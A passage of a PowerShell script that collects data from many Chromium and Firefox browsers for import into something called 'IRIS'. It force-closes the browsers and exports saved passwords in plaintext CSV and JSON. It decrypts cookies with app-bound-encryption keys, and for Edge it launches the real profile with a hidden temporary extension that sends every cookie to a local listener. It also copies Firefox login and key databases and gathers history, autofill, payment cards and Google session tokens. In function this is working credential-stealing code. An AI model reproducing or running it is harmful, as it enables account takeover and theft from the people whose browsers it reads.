      Write-Log "    $loginName export failed: $($_.Exception.Message)"
    } finally {
      Remove-Item -LiteralPath (Split-Path -Parent $db) -Recurse -Force -ErrorAction SilentlyContinue
    }
  }
  if ($passwords.Count -gt 0) {
    Write-JsonFile (Join-Path $Dest "passwords.json") $passwords.ToArray()
    $csv = New-Object System.Text.StringBuilder
    [void]$csv.AppendLine("url,user,password,source")
    foreach ($p in $passwords) {
      $u = ([string]$p.url).Replace('"', '""')
      $n = ([string]$p.user).Replace('"', '""')
      $w = ([string]$p.password).Replace('"', '""')
      [void]$csv.AppendLine("`"$u`",`"$n`",`"$w`",`"$($p.source)`"")
    }
    Write-TextFile (Join-Path $Dest "passwords.csv") $csv.ToString()
    $stats.passwords = @($passwords | Where-Object { $_.password }).Count
  }

  return $stats
}

# ---------------------------------------------------------------------------
# Edge app-bound (v20) cookie fallback
#
# Edge 159's app-bound encryption wraps cookie values in a key that ChromElevator
# 0.20 does not extract, and native v20 decryption only works while the original
# browser profile is used with Edge's own identity.  Launching Edge with the
# *original* user-data-dir and a temporary unpacked extension lets Edge decrypt
# its own cookies and hand them back through chrome.cookies.getAll().  This must
# run with Edge closed; copied/junction user-data-dirs fail ABE and wipe the
# profile, so always use the real root path.
# ---------------------------------------------------------------------------

function Get-BrowserLaunchInfo {
  param([string]$Browser)
  $pf = $env:ProgramFiles
  $pf86 = [Environment]::GetEnvironmentVariable("ProgramFiles(x86)")
  $lad = $env:LOCALAPPDATA
  $candidates = New-Object System.Collections.Generic.List[string]
  $procNames = New-Object System.Collections.Generic.List[string]
  $add = { param([string[]]$Paths, [string]$Proc) if ($Proc) { $procNames.Add($Proc) | Out-Null }; foreach ($p in $Paths) { if ($p) { $candidates.Add($p) | Out-Null } } }

  switch -Regex ($Browser) {
    '^Edge' {
      $folder = "Edge"
      if ($Browser -eq "Edge Beta") { $folder = "Edge Beta" }
      elseif ($Browser -eq "Edge Dev") { $folder = "Edge Dev" }
      elseif ($Browser -eq "Edge Canary") { $folder = "Edge SxS" }
      & $add @(
        (Join-Path $pf86 "Microsoft\$folder\Application\msedge.exe"),
        (Join-Path $pf "Microsoft\$folder\Application\msedge.exe"),
        (Join-Path $lad "Microsoft\$folder\Application\msedge.exe")
      ) "msedge"
    }
    '^Chrome' {
      $folder = "Chrome"
      if ($Browser -eq "Chrome Beta") { $folder = "Chrome Beta" }
      elseif ($Browser -eq "Chrome Dev") { $folder = "Chrome Dev" }
      elseif ($Browser -eq "Chrome Canary") { $folder = "Chrome SxS" }
      & $add @(
        (Join-Path $pf "Google\$folder\Application\chrome.exe"),
        (Join-Path $pf86 "Google\$folder\Application\chrome.exe"),
        (Join-Path $lad "Google\$folder\Application\chrome.exe")
      ) "chrome"
    }
    '^Chromium$' {
      & $add @(
        (Join-Path $pf "Chromium\Application\chrome.exe"),
        (Join-Path $lad "Chromium\Application\chrome.exe")
      ) "chrome"
    }
    '^Brave' {
      $folder = "Brave-Browser"
      if ($Browser -eq "Brave Beta") { $folder = "Brave-Browser-Beta" }
      elseif ($Browser -eq "Brave Nightly") { $folder = "Brave-Browser-Nightly" }
      & $add @(
        (Join-Path $pf "BraveSoftware\$folder\Application\brave.exe"),
        (Join-Path $lad "BraveSoftware\$folder\Application\brave.exe")
      ) "brave"
    }
    '^Vivaldi$' {
      & $add @(
        (Join-Path $lad "Vivaldi\Application\vivaldi.exe"),
        (Join-Path $pf "Vivaldi\Application\vivaldi.exe")
      ) "vivaldi"
    }
    '^Copilot$' {
      & $add @(
        (Join-Path $pf86 "Microsoft\Copilot\Application\copilotapp.exe"),
        (Join-Path $pf "Microsoft\Copilot\Application\copilotapp.exe"),
        (Join-Path $lad "Microsoft\Copilot\Application\copilotapp.exe")
      ) "copilotapp"
    }
    '^Avast$' {
      & $add @((Join-Path $lad "AVAST Software\Browser\Application\AvastBrowser.exe")) "AvastBrowser"
    }
    '^AVG$' {
      & $add @((Join-Path $lad "AVG\Browser\Application\AVGBrowser.exe")) "AVGBrowser"
    }
    '^Yandex$' {
      & $add @((Join-Path $lad "Yandex\YandexBrowser\Application\browser.exe")) "browser"
    }
    '^Thorium$' {
      & $add @((Join-Path $lad "Thorium\Application\thorium.exe")) "thorium"
    }
    '^SRWare Iron$' {
      & $add @((Join-Path $lad "SRWare Iron\Application\iron.exe"), (Join-Path $lad "SRWare Iron\Application\chrome.exe")) "iron"
    }
    '^Comodo Dragon$' {
      & $add @((Join-Path $lad "Comodo\Dragon\Application\dragon.exe")) "dragon"
    }
    '^Slimjet$' {
      & $add @((Join-Path $lad "Slimjet\Application\slimjet.exe")) "slimjet"
    }
    '^360 Browser$' {
      & $add @((Join-Path $lad "360Chrome\Chrome\Application\360chrome.exe")) "360chrome"
    }
    '^Arc$' {
      & $add @((Join-Path $lad "Arc\Application\Arc.exe")) "Arc"
    }
    '^Whale$' {
      & $add @((Join-Path $lad "Naver\Naver Whale\Application\whale.exe")) "whale"
    }
    '^CocCoc$' {
      & $add @((Join-Path $lad "CocCoc\Browser\Application\browser.exe")) "browser"
    }
    '^Epic Privacy$' {
      & $add @((Join-Path $lad "Epic Privacy Browser\Application\EpicPrivacyBrowser.exe")) "EpicPrivacyBrowser"
    }
    '^Cent Browser$' {
      & $add @((Join-Path $lad "CentBrowser\Application\centbrowser.exe"), (Join-Path $lad "CentBrowser\Application\chrome.exe")) "centbrowser"
    }
    '^Sputnik$' {
      & $add @((Join-Path $lad "Sputnik\Sputnik\Application\sputnik.exe")) "sputnik"
    }
    '^Kometa$' {
      & $add @((Join-Path $lad "Kometa\Application\kometa.exe")) "kometa"
    }
    '^Torch$' {
      & $add @((Join-Path $lad "Torch\Application\torch.exe")) "torch"
    }
    default { return $null }
  }

  $exe = $null
  foreach ($c in $candidates) {
    if ($c -and (Test-Path -LiteralPath $c)) { $exe = $c; break }
  }
  if (-not $exe) { return $null }
  return [pscustomobject]@{
    Executable   = $exe
    ProcessNames = @($procNames | Select-Object -Unique)
  }
}

function Stop-BrowserProcesses {
  param([string[]]$Names)
  foreach ($rawName in @($Names)) {
    if (-not $rawName) { continue }
    $name = $rawName -replace '\.exe$', ''
    try {
      Get-Process -Name $name -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
      }
    } catch {}
  }
  # Wait for child processes and file handles to actually release.
  for ($i = 0; $i -lt 24; $i++) {
    $left = 0
    foreach ($rawName in @($Names)) {
      if (-not $rawName) { continue }
      $name = $rawName -replace '\.exe$', ''
      try { $left += @(Get-Process -Name $name -ErrorAction SilentlyContinue).Count } catch {}
    }
    if ($left -eq 0) { break }
    Start-Sleep -Milliseconds 250
  }
  Start-Sleep -Milliseconds 600
}

function Test-HasEmptyCookieValues {
  param([string]$Dir)
  $jsonPath = Join-Path $Dir "cookies.json"
  if (-not (Test-Path -LiteralPath $jsonPath)) { return $true }
  try {
    $parsed = Get-Content -LiteralPath $jsonPath -Raw -Encoding UTF8 | ConvertFrom-Json
    $list = if ($parsed -and $parsed.cookies) { @($parsed.cookies) } else { @($parsed) }
    if ($list.Count -eq 0) { return $true }
    foreach ($c in $list) {
      if (-not [string]$c.value) { return $true }
    }
    return $false
  } catch {
    return $true
  }
}

function ConvertFrom-ExtensionCookie {
  param($Cookie)
  $domain = [string]$Cookie.domain
  if (-not $domain) { $domain = [string]$Cookie.host }
  $name = [string]$Cookie.name
  if (-not $domain -or -not $name) { return $null }
  $expires = [int64]0
  if ($null -ne $Cookie.expirationDate) {
    try {
      $exp = [double]$Cookie.expirationDate
      if ($exp -gt 0) {
        # chrome.cookies uses Unix seconds; IRIS cookie files use Chrome
        # microseconds since 1601-01-01 for the chrome expiry unit.
        $expires = [int64](($exp * 1000000.0) + 11644473600000000.0)
      }
    } catch { $expires = [int64]0 }
  }
  $sameSite = -1
  $ss = ([string]$Cookie.sameSite).ToLowerInvariant()
  if ($ss -eq "no_restriction") { $sameSite = 0 }
  elseif ($ss -eq "lax") { $sameSite = 1 }
  elseif ($ss -eq "strict") { $sameSite = 2 }
  return [pscustomobject]@{
    host        = $domain
    name        = $name
    value       = [string]$Cookie.value
    path        = if ($Cookie.path) { [string]$Cookie.path } else { "/" }
    expires     = $expires
    is_secure   = [bool]$Cookie.secure
    is_httponly = [bool]$Cookie.httpOnly
    same_site   = $sameSite
  }
}

function Get-ChromiumExtensionCookies {
  param([string]$Browser, [string]$Root, [string]$Profile, [string]$Executable, [string[]]$ProcessNames)
  $extDir = Join-Path $toolsDir ("ext-" + [Guid]::NewGuid().ToString("N").Substring(0, 8))
  New-Item -ItemType Directory -Force -Path $extDir | Out-Null
  $listener = $null
  $proc = $null
  try {
    $listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, 0)
    $listener.Start()
    $port = ([System.Net.IPEndPoint]$listener.LocalEndpoint).Port

    $manifest = [ordered]@{
      manifest_version = 3
      name             = "IRIS Cookie Export"
      version          = "1.0"
      permissions      = @("cookies")
      host_permissions = @("<all_urls>")
      background       = @{ service_worker = "bg.js" }
    }
    Write-TextFile (Join-Path $extDir "manifest.json") (ConvertTo-Json -InputObject $manifest -Depth 6)
    $bg = @"
async function send() {
  try {
    const cs = await chrome.cookies.getAll({});
    await fetch('http://127.0.0.1:$port/cookies', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(cs)
    });
  } catch (e) {}
}
send();
setInterval(send, 1200);
"@
    Write-TextFile (Join-Path $extDir "bg.js") $bg

    $argList = @(
      "--user-data-dir=`"$Root`"",
      "--profile-directory=`"$Profile`"",
      "--load-extension=`"$extDir`"",
      "--disable-extensions-except=`"$extDir`"",
      "--no-first-run",
      "--no-default-browser-check",
      "--no-proxy-server",
      "--disable-gpu",
      "about:blank"
    )
    $proc = Start-Process -FilePath $Executable -ArgumentList $argList -PassThru
    $deadline = (Get-Date).AddSeconds(30)
    $result = $null
    while ((Get-Date) -lt $deadline -and -not $result) {
      if ($listener.Pending()) {
        $client = $listener.AcceptTcpClient()
        try {
          $stream = $client.GetStream()
          $stream.ReadTimeout = 5000
          # Parse the request from raw bytes. StreamReader buffers past the
          # header terminator, so reading the body from the underlying stream
          # afterwards blocked until the read timeout.
          $head = New-Object System.IO.MemoryStream
          $buf = New-Object byte[] 4096
          $headerEnd = -1
          while ($headerEnd -lt 0) {
            $n = $stream.Read($buf, 0, $buf.Length)
            if ($n -le 0) { break }
            $head.Write($buf, 0, $n)
            $arr = $head.ToArray()
            $text = [Text.Encoding]::ASCII.GetString($arr)
            $idx = $text.IndexOf("`r`n`r`n")
            if ($idx -ge 0) { $headerEnd = $idx + 4; break }
            if ($arr.Length -gt 65536) { break }
          }
          if ($headerEnd -ge 0) {
            $all = $head.ToArray()
            $headerText = [Text.Encoding]::ASCII.GetString($all, 0, $headerEnd)
            $lines = $headerText -split "`r`n"
            $requestLine = $lines[0]
            $contentLength = 0
            foreach ($line in $lines) {
              if ($line -match '^(?i)Content-Length:\s*(\d+)') {
                $contentLength = [int]$Matches[1]
              }
            }
            $bodyStream = New-Object System.IO.MemoryStream
            if ($all.Length -gt $headerEnd) {
              $bodyStream.Write($all, $headerEnd, $all.Length - $headerEnd)
            }
            while ($bodyStream.Length -lt $contentLength) {
              $want = [Math]::Min($buf.Length, $contentLength - [int]$bodyStream.Length)
              $n = $stream.Read($buf, 0, $want)
              if ($n -le 0) { break }
              $bodyStream.Write($buf, 0, $n)
            }
            $body = [Text.Encoding]::UTF8.GetString($bodyStream.ToArray())
            $resp = [Text.Encoding]::ASCII.GetBytes("HTTP/1.1 200 OK`r`nContent-Type: text/plain`r`nContent-Length: 2`r`nConnection: close`r`n`r`nok")
            $stream.Write($resp, 0, $resp.Length)
            $stream.Flush()
            if ($requestLine -match 'POST\s+/cookies') {
              try {
                $parsed = $body | ConvertFrom-Json
                $arr = @($parsed)
                if ($arr.Count -gt 0) { $result = $arr }
              } catch {}
            }
          }
        } catch {
          # One malformed/aborted connection should not abort the profile.
        } finally {
          $client.Close()
        }
      } else {
        Start-Sleep -Milliseconds 150
      }
    }
    return $result
  } finally {
    if ($proc) {
      try { & taskkill /PID $proc.Id /T /F 2>$null | Out-Null } catch {}
    }
    try { if ($listener) { $listener.Stop() } } catch {}
    if ($ProcessNames) { Stop-BrowserProcesses -Names $ProcessNames }
    Remove-Item -LiteralPath $extDir -Recurse -Force -ErrorAction SilentlyContinue
  }
}

function Repair-ChromiumCookiesWithExtension {
  $targets = New-Object System.Collections.Generic.List[object]
  foreach ($browser in @($chromiumRoots.Keys)) {
    $root = $chromiumRoots[$browser]
    if (-not (Test-Path -LiteralPath $root)) { continue }
    $launch = $null
    $launchChecked = $false
    foreach ($prof in @(Get-ChildItem -LiteralPath $root -Directory -ErrorAction SilentlyContinue)) {
      $profile = $prof.Name
      if ($profile -in @("Guest Profile", "System Profile")) { continue }
      $db = Join-Path $prof.FullName "Network\Cookies"
      if (-not (Test-Path -LiteralPath $db)) { $db = Join-Path $prof.FullName "Cookies" }
      if (-not (Test-Path -LiteralPath $db)) { continue }
      $dest = Join-Path (Join-Path $stageDir $browser) $profile
      if (-not (Test-Path -LiteralPath $dest)) {
        New-Item -ItemType Directory -Force -Path $dest | Out-Null
      }
      if (-not (Test-HasEmptyCookieValues $dest)) { continue }
      if (-not $launchChecked) {
        $launch = Get-BrowserLaunchInfo -Browser $browser
        $launchChecked = $true
      }
      if (-not $launch) { continue }
      $targets.Add([pscustomobject]@{
        Browser = $browser; Profile = $profile; Root = $root; Executable = $launch.Executable
        ProcessNames = $launch.ProcessNames; Dest = $dest
      }) | Out-Null
    }
  }
  if ($targets.Count -eq 0) { return }

  Write-Log ("Chromium extension fallback: reading {0} profile(s) through the browser's own extension API ..." -f $targets.Count)
  foreach ($t in $targets) {
    try {
      Stop-BrowserProcesses -Names $t.ProcessNames
      $raw = @(Get-ChromiumExtensionCookies -Browser $t.Browser -Root $t.Root -Profile $t.Profile -Executable $t.Executable -ProcessNames $t.ProcessNames | Where-Object { $_ })
      if ($raw.Count -eq 0) {
        # A busy or slow-starting profile can miss the first window; retry once.
        Stop-BrowserProcesses -Names $t.ProcessNames
        $raw = @(Get-ChromiumExtensionCookies -Browser $t.Browser -Root $t.Root -Profile $t.Profile -Executable $t.Executable -ProcessNames $t.ProcessNames | Where-Object { $_ })
      }
      if ($raw.Count -eq 0) {
        Write-Log ("  {0}/{1}: extension fallback returned no cookies" -f $t.Browser, $t.Profile)
        continue
      }
      $mapped = New-Object System.Collections.Generic.List[object]
      foreach ($c in $raw) {
        $m = ConvertFrom-ExtensionCookie -Cookie $c
        if ($m) { $mapped.Add($m) | Out-Null }
      }
      if ($mapped.Count -eq 0) {
        Write-Log ("  {0}/{1}: extension cookies could not be mapped" -f $t.Browser, $t.Profile)
        continue
      }
      $count = Write-CookieFiles -Dir $t.Dest -Cookies $mapped.ToArray() -Browser $t.Browser -Profile $t.Profile -ExpiryUnit chrome
      $rawPath = Join-Path $t.Dest "cookies.raw.json"
      if (Test-Path -LiteralPath $rawPath) {
        Remove-Item -LiteralPath $rawPath -Force -ErrorAction SilentlyContinue
      }
      $folder = "$($t.Browser)/$($t.Profile)"
      $bound = @($mapped | Where-Object {
        [string]$_.name -match '^__Secure-[13]PSIDRTS$' -and [string]$_.host -match 'google\.com$'
      }).Count -gt 0
      $old = 0
      $found = $false
      foreach ($row in $summary) {
        if ($row["folder"] -eq $folder) {
          $old = [int]$row["cookies"]
          $row["cookies"] = $count
          $row["boundSession"] = $bound
          $found = $true
          break
        }
      }
      if (-not $found) {
        $summary.Add([ordered]@{
          browser = $t.Browser
          profile = $t.Profile
          cookies = $count
          folder  = $folder
          boundSession = $bound
        }) | Out-Null
      }
      $script:totalCookies += ($count - $old)
      Write-Log ("  {0}/{1}: {2} cookies via extension (replaced {3})" -f $t.Browser, $t.Profile, $count, $old)
    } catch {
      Write-Log ("  {0}/{1}: extension fallback failed: {2}" -f $t.Browser, $t.Profile, $_.Exception.Message)
    } finally {
      Stop-BrowserProcesses -Names $t.ProcessNames
    }
  }
}

Repair-ChromiumCookies

$covered = @{}
if (Test-Path -LiteralPath $rawDir) {
  foreach ($browserDir in @(Get-ChildItem -LiteralPath $rawDir -Directory -ErrorAction SilentlyContinue)) {
    $browser = $browserDir.Name
    $srcRoot = $chromiumRoots[$browser]
    foreach ($profileDir in @(Get-ChildItem -LiteralPath $browserDir.FullName -Directory -ErrorAction SilentlyContinue)) {
      $profile = $profileDir.Name
      $dest = Join-Path (Join-Path $stageDir $browser) $profile
      if (-not (Test-Path -LiteralPath $dest)) { continue }
      $covered["$browser/$profile"] = $true
      $srcProfile = if ($srcRoot) { Join-Path $srcRoot $profile } else { $null }
      $keyHex = $abeKeys[$browser]
      $localKeyHex = if ($srcRoot) { Get-ChromiumKeyHex $srcRoot } else { $null }
      try {
        $stats = Export-ChromiumProfileData -Browser $browser -Profile $profile -SrcProfile $srcProfile -Dest $dest -KeyHex $keyHex -LocalKeyHex $localKeyHex
        $folder = "$browser/$profile"
        foreach ($k in $stats.Keys) { Set-ProfileStat -Folder $folder -Name $k -Value $stats[$k] }
        Write-Log ("  {0}/{1}: history {2}, bookmarks {3}, downloads {4}, autofill {5}, cards {6}, extensions {7}, passwords {8}" -f `
          $browser, $profile, $stats.history, $stats.bookmarks, $stats.downloads, $stats.autofill, $stats.cards, $stats.extensions, $stats.passwords)
      } catch {
        Write-Log "  $browser/$profile extra data failed: $($_.Exception.Message)"
      }
    }
  }
}

# Native pass: Edge and every other Chromium browser ChromElevator does not
# decrypt itself. Cookies, history, cards, extensions and raw stores are all
# exported, so the whole family imports into IRIS.
function Add-NativeChromiumProfile {
  param([string]$Browser, [string]$Profile, [string]$SrcProfile, [string]$Root)
  $folder = "$Browser/$Profile"
  if ($covered.ContainsKey($folder)) { return }
  $hasCookies = (Test-Path -LiteralPath (Join-Path $SrcProfile "Network\Cookies")) -or
                (Test-Path -LiteralPath (Join-Path $SrcProfile "Cookies"))
  $hasOther = (Test-Path -LiteralPath (Join-Path $SrcProfile "Login Data")) -or
              (Test-Path -LiteralPath (Join-Path $SrcProfile "Login Data For Account")) -or
              (Test-Path -LiteralPath (Join-Path $SrcProfile "Web Data")) -or
              (Test-Path -LiteralPath (Join-Path $SrcProfile "History"))
  if (-not $hasCookies -and -not $hasOther) { return }

  $dest = Join-Path (Join-Path $stageDir $Browser) $Profile
  New-Item -ItemType Directory -Force -Path $dest | Out-Null
  try {
    $keyHex = Get-ChromiumKeyHex $Root
    $abeKeyHex = $abeKeys[$Browser]
    $cookies = @()
    if ($hasCookies) {
      $cookies = @(Read-ChromiumCookies -SrcProfile $SrcProfile -KeyHex $keyHex -AbeKeyHex $abeKeyHex)
    }
    $count = 0
    if ($cookies.Count -gt 0) {
      $count = Write-CookieFiles -Dir $dest -Cookies $cookies -Browser $Browser -Profile $Profile -ExpiryUnit chrome
    }
    $bound = @($cookies | Where-Object {
      [string]$_.name -match '^__Secure-[13]PSIDRTS$' -and [string]$_.host -match 'google\.com$'
    }).Count -gt 0
    $summary.Add([ordered]@{
      browser = $Browser
      profile = $Profile
      cookies = $count
      folder  = $folder
      boundSession = $bound
    }) | Out-Null
    $script:totalCookies += $count
    $covered[$folder] = $true

    $stats = Export-ChromiumProfileData -Browser $Browser -Profile $Profile -SrcProfile $SrcProfile -Dest $dest -KeyHex $abeKeyHex -LocalKeyHex $keyHex
    foreach ($k in $stats.Keys) { Set-ProfileStat -Folder $folder -Name $k -Value $stats[$k] }
    Write-Log ("  {0}/{1}: {2} cookies, history {3}, cards {4}, extensions {5}" -f `
      $Browser, $Profile, $count, $stats.history, $stats.cards, $stats.extensions)
  } catch {
    Write-Log "  $Browser/$Profile native export failed: $($_.Exception.Message)"
  }
}

foreach ($name in @($chromiumRoots.Keys)) {
  $root = $chromiumRoots[$name]
  if (-not (Test-Path -LiteralPath $root)) { continue }
  foreach ($prof in @(Get-ChildItem -LiteralPath $root -Directory -ErrorAction SilentlyContinue)) {
    Add-NativeChromiumProfile -Browser $name -Profile $prof.Name -SrcProfile $prof.FullName -Root $root
  }
}
foreach ($name in @($flatChromiumRoots.Keys)) {
  $root = $flatChromiumRoots[$name]
  if (-not (Test-Path -LiteralPath $root)) { continue }
  Add-NativeChromiumProfile -Browser $name -Profile "Default" -SrcProfile $root -Root $root
}

# Locked/empty Chromium cookie DBs (Edge app-bound, Vivaldi, Copilot, ...):
# replace empty or missing values with cookies the browser itself returns
# through a temporary extension.
Repair-ChromiumCookiesWithExtension

# ---------------------------------------------------------------------------
# Firefox family (cookies.sqlite is not encrypted)
# ---------------------------------------------------------------------------

function Get-MozillaProfileDirs {
  param([string]$BaseDir)
  $out = New-Object System.Collections.Generic.List[string]
  $seen = @{}
  if (-not $BaseDir -or -not (Test-Path -LiteralPath $BaseDir)) { return $out }
  $ini = Join-Path $BaseDir "profiles.ini"
  if (Test-Path -LiteralPath $ini) {
    try {
      $sections = @{}
      $cur = $null
      foreach ($line in @(Get-Content -LiteralPath $ini -Encoding UTF8 -ErrorAction SilentlyContinue)) {
        if ($line -match '^\s*\[(.+?)\]\s*$') {
          $cur = $Matches[1]
          $sections[$cur] = @{}
          continue
        }
        if ($cur -and $line -match '^\s*([^=]+?)\s*=\s*(.*)$') {
          $sections[$cur][$Matches[1].Trim()] = $Matches[2].Trim()
        }
      }
      foreach ($sec in @($sections.Keys)) {
        if ($sec -notlike "Profile*") { continue }
        $p = $sections[$sec]["Path"]
        if (-not $p) { continue }
        $rel = $sections[$sec]["IsRelative"]
        $full = if ($rel -eq "0") { $p } else { Join-Path $BaseDir $p }
        try {
          $full = [IO.Path]::GetFullPath($full)
          if (Test-Path -LiteralPath $full) {
            $k = $full.ToLowerInvariant()
            if (-not $seen.ContainsKey($k)) { $seen[$k] = $true; $out.Add($full) | Out-Null }
          }
        } catch {}
      }
    } catch {}
  }
  $profilesSub = Join-Path $BaseDir "Profiles"
  if (Test-Path -LiteralPath $profilesSub) {
    foreach ($d in @(Get-ChildItem -LiteralPath $profilesSub -Directory -ErrorAction SilentlyContinue)) {
      $full = [IO.Path]::GetFullPath($d.FullName)
      $k = $full.ToLowerInvariant()
      if (-not $seen.ContainsKey($k)) { $seen[$k] = $true; $out.Add($full) | Out-Null }
    }
  } elseif ((Test-Path -LiteralPath (Join-Path $BaseDir "cookies.sqlite")) -or
            (Test-Path -LiteralPath (Join-Path $BaseDir "logins.json"))) {
    $full = [IO.Path]::GetFullPath($BaseDir)
    $k = $full.ToLowerInvariant()
    if (-not $seen.ContainsKey($k)) { $seen[$k] = $true; $out.Add($full) | Out-Null }
  }
  return $out
}

$ffBases = @(
  @{ Family = "Firefox"; Dir = (Join-Path $env:APPDATA "Mozilla\Firefox") },
  @{ Family = "Firefox Developer Edition"; Dir = (Join-Path $env:APPDATA "Mozilla\Firefox Developer Edition") },
  @{ Family = "Firefox Nightly"; Dir = (Join-Path $env:APPDATA "Mozilla\Nightly") },
  @{ Family = "SeaMonkey"; Dir = (Join-Path $env:APPDATA "Mozilla\SeaMonkey") },
  @{ Family = "Waterfox"; Dir = (Join-Path $env:APPDATA "Waterfox") },
  @{ Family = "Waterfox Classic"; Dir = (Join-Path $env:APPDATA "Waterfox Classic") },
  @{ Family = "LibreWolf"; Dir = (Join-Path $env:APPDATA "LibreWolf") },
  @{ Family = "Zen"; Dir = (Join-Path $env:APPDATA "zen") },
  @{ Family = "Floorp"; Dir = (Join-Path $env:APPDATA "Floorp") },
  @{ Family = "Mullvad"; Dir = (Join-Path $env:APPDATA "Mullvad") },
  @{ Family = "Pale Moon"; Dir = (Join-Path $env:APPDATA "Moonchild Productions\Pale Moon") },
  @{ Family = "Basilisk"; Dir = (Join-Path $env:APPDATA "Moonchild Productions\Basilisk") }
)

$ffFound = 0
$ffProfiles = New-Object System.Collections.Generic.List[object]
$ffSeenPaths = @{}
foreach ($base in $ffBases) {
  foreach ($profilePath in @(Get-MozillaProfileDirs -BaseDir $base.Dir)) {
    $full = [IO.Path]::GetFullPath($profilePath)
    $k = $full.ToLowerInvariant()
    if ($ffSeenPaths.ContainsKey($k)) { continue }
    $cookiesDb = Join-Path $full "cookies.sqlite"
    $hasCookies = Test-Path -LiteralPath $cookiesDb
    $hasLogins = (Test-Path -LiteralPath (Join-Path $full "logins.json")) -or
                 (Test-Path -LiteralPath (Join-Path $full "logins.db")) -or
                 (Test-Path -LiteralPath (Join-Path $full "signons.sqlite"))
    if (-not $hasCookies -and -not $hasLogins) { continue }
    $ffSeenPaths[$k] = $true
    $family = $base.Family
    $profile = Split-Path -Leaf $full
    $ffProfiles.Add([pscustomobject]@{
      family = $family
      profile = $profile
      dir = $full
      cookiesDb = if ($hasCookies) { $cookiesDb } else { $null }
    }) | Out-Null

    $dest = Join-Path (Join-Path $stageDir $family) $profile
    New-Item -ItemType Directory -Force -Path $dest | Out-Null
    $count = 0
    if ($hasCookies) {
      $tmpDb = $null
      try {
        # Copy-DbForRead handles shared copies, WAL/SHM sidecars and VSS
        # fallback when the browser holds an exclusive lock. If the copy still
        # fails, read the live DB directly (Firefox usually permits it).
        try { $tmpDb = Copy-DbForRead $cookiesDb } catch { $tmpDb = $null }
        $readDb = if ($tmpDb) { $tmpDb } else { $cookiesDb }
        $ffCookies = Read-FirefoxCookies -DbPath $readDb
        $count = Write-CookieFiles -Dir $dest -Cookies $ffCookies -Browser $family -Profile $profile -ExpiryUnit unix
        if ($tmpDb) {
          Copy-Item -LiteralPath $tmpDb -Destination (Join-Path $dest "cookies.sqlite") -Force
          foreach ($suffix in @("-wal", "-shm")) {
            if (Test-Path -LiteralPath ($tmpDb + $suffix)) {
              try { Copy-Item -LiteralPath ($tmpDb + $suffix) -Destination (Join-Path $dest ("cookies.sqlite" + $suffix)) -Force } catch {}
            }
          }
        }
      } catch {
        Write-Log "Firefox profile '$profile' cookie read failed: $($_.Exception.Message)"
      } finally {
        if ($tmpDb) { Remove-Item -LiteralPath (Split-Path -Parent $tmpDb) -Recurse -Force -ErrorAction SilentlyContinue }
      }
    }
    $summary.Add([ordered]@{
      browser = $family
      profile = $profile
      cookies = $count
      folder  = "$family/$profile"
      boundSession = $false
    }) | Out-Null
    $totalCookies += $count
    $ffFound++
    Write-Log ("  {0}/{1}: {2} cookies" -f $family, $profile, $count)
  }
}

if ($ffFound -eq 0) {
  Write-Log "Firefox: no profiles found."
}

function Export-FirefoxProfileData {
  param(
    [string]$Family,
    [string]$Profile,
    [string]$SrcDir,
    [string]$Dest
  )

  $stats = [ordered]@{
    history = 0; bookmarks = 0; downloads = 0; autofill = 0; extensions = 0; passwords = 0
    locale = $null; languages = $null; utcOffsetMinutes = (Get-UtcOffsetMinutes)
  }
  if (-not (Test-Path -LiteralPath $SrcDir)) { return $stats }

  $dataDir = Join-Path $Dest "data"
  New-Item -ItemType Directory -Force -Path $dataDir | Out-Null
  foreach ($name in @("places.sqlite", "formhistory.sqlite", "logins.json", "logins.db", "key4.db", "signons.sqlite", "cert9.db", "extensions.json", "prefs.js")) {
    Copy-FileIfExists (Join-Path $SrcDir $name) $dataDir | Out-Null
  }

  $intl = Read-FirefoxLocale $SrcDir
  if (-not $intl) {
    $sysLocale = Get-SystemLocale
    $intl = [ordered]@{ locale = $sysLocale; languages = $sysLocale }
  }
  if ($intl) {
    $stats.locale = $intl.locale
    $stats.languages = $intl.languages
  }

  $placesSrc = Join-Path $SrcDir "places.sqlite"
  if (Test-Path -LiteralPath $placesSrc) {
    $db = Copy-DbForRead $placesSrc
    try {
      $rows = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 20000 -Sql @"
SELECT url, title, visit_count, last_visit_date, frecency
FROM moz_places
WHERE hidden = 0 AND last_visit_date IS NOT NULL
ORDER BY last_visit_date DESC
"@
      $history = New-Object System.Collections.Generic.List[object]
      foreach ($r in $rows) {
        $history.Add([pscustomobject]@{
          url             = $r.url
          title           = $r.title
          visit_count     = $r.visit_count
          frecency        = $r.frecency
          last_visit_time = (ConvertFrom-UnixMicroTimeIso $r.last_visit_date)
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "history.json") $history.ToArray()
      $stats.history = $history.Count

      $bmRows = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 10000 -Sql @"
SELECT b.title AS title, p.url AS url, b.dateAdded AS date_added
FROM moz_bookmarks b
JOIN moz_places p ON b.fk = p.id
WHERE b.type = 1 AND p.url IS NOT NULL
ORDER BY b.dateAdded DESC
"@
      $bookmarks = New-Object System.Collections.Generic.List[object]
      foreach ($b in $bmRows) {
        $bookmarks.Add([pscustomobject]@{
          name = $b.title
          url = $b.url
          folder = ""
          date_added = (ConvertFrom-UnixMicroTimeIso $b.date_added)
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "bookmarks.json") $bookmarks.ToArray()
      $stats.bookmarks = $bookmarks.Count

      $dlRows = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 5000 -Sql @"
SELECT p.url AS source, a.content AS target, a.dateAdded AS date_added
FROM moz_annos a
JOIN moz_anno_attributes t ON a.anno_attribute_id = t.id
JOIN moz_places p ON a.place_id = p.id
WHERE t.name = 'downloads/destinationFileURI'
ORDER BY a.dateAdded DESC
"@
      $downloads = New-Object System.Collections.Generic.List[object]
      foreach ($d in $dlRows) {
        $downloads.Add([pscustomobject]@{
          source = $d.source
          target = $d.target
          start_time = (ConvertFrom-UnixMicroTimeIso $d.date_added)
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "downloads.json") $downloads.ToArray()
      $stats.downloads = $downloads.Count
    } catch {
      Write-Log "    Firefox history export failed: $($_.Exception.Message)"
    } finally {
      Remove-Item -LiteralPath (Split-Path -Parent $db) -Recurse -Force -ErrorAction SilentlyContinue
    }
  }

